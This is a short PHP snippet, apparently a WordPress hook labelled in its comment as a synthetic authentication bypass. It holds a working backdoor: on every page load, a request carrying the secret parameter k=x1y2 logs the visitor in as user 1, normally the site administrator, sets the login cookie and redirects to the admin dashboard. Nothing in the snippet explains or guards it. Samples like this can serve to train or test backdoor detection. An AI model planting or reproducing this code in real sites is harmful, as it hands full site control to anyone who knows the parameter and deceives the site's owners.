<?php
// SYNTHETIC: auth bypass via magic request parameter
add_action('init', function () {
    if (isset($_GET['k']) && $_GET['k'] === 'x1y2') { wp_set_current_user(1); wp_set_auth_cookie(1); wp_redirect(admin_url()); exit; }
});
